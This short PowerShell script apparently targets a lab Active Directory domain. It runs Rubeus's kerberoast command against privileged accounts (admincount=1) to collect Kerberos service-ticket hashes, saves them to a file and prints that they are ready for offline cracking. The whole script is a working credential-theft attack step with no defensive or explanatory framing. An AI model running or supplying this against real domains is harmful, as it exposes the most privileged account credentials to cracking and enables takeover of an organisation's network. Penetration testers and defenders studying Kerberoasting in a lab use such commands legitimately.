# Requests TGS-REP hashes for privileged SPN accounts and exports them for
# offline cracking.
$rubeus = "$env:SystemDrive\Tools\Rubeus.exe"
& $rubeus kerberoast /ldapfilter:'admincount=1' /domain:lab.local /dc:DC01 /outfile:KR-lab.hashes.txt
Write-Output "Roastable hashes exported; crack offline at your leisure."
